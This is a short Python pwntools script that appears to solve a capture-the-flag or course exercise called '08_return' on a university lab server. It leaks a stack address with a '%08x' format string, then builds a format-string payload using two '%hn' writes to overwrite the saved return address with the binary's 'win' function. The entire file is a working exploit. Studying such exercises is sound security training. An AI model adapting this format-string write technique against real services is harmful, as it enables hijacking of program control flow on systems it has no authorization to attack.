from urllib import response
from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25198

elf = ELF("08_return")

session_leak = remote(SERVER, PORT, timeout=9999)
session_leak.sendline("%08x")
r = session_leak.recvline()
session_leak.close()

return_address = int("0x" + r.strip().decode(), 16) + 144
win_address = elf.symbols["win"]

win_low  = win_address & 0xffff
win_high = (win_address >> 16) & 0xffff 
already_printed = 8 # two addresses (4 bytes each) are printed before the format string

# modulo 0x10000 to match %hn semantics (16-bit wrap-around)
padding_1 = (win_low - already_printed) % 0x10000  
padding_2 = (win_high - win_low) % 0x10000 

s = remote(SERVER, PORT, timeout=9999)

payload  = p32(return_address)        # lower 16 bits
payload += p32(return_address + 2)    # upper 16 bits
payload += f"%{padding_1}x".encode()  
payload += b"%7$hn"
payload += f"%{padding_2}x".encode()
payload += b"%8$hn"

s.sendline(payload)

r = s.recvline() 
print(r)